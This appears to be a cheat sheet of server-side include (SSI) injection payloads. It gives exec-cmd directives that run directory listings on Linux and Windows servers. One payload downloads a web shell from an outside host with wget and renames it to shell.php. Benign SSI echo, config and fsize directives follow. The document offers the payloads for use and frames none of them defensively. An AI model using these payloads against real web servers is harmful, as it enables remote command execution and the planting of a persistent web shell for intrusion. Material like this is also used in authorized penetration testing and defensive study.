Linux:

List files of directory:

<!--#exec cmd="ls" -->

Access directories:

<!--#exec cmd="cd /root/dir/">

Execution script:

<!--#exec cmd="wget http://mysite.com/shell.txt | rename shell.txt shell.php" -->

Windows:

List files of directory:

<!--#exec cmd="dir" -->

Access directories:

<!--#exec cmd="cd C:\admin\dir">

Example 2
Other SSI examples that can be used to access and set server information:

To change the error message output:

<!--#config errmsg="File not found, informs users and password"-->

To show current document filename:

<!--#echo var="DOCUMENT_NAME" -->

To show virtual path and filename:

<!--#echo var="DOCUMENT_URI" -->

Using the “config” command and “timefmt” parameter, it is possible to control the date and time output format:

<!--#config timefmt="A %B %d %Y %r"-->

Using the “fsize” command, it is possible to print the size of selected file:

<!--#fsize file="ssi.shtml" -->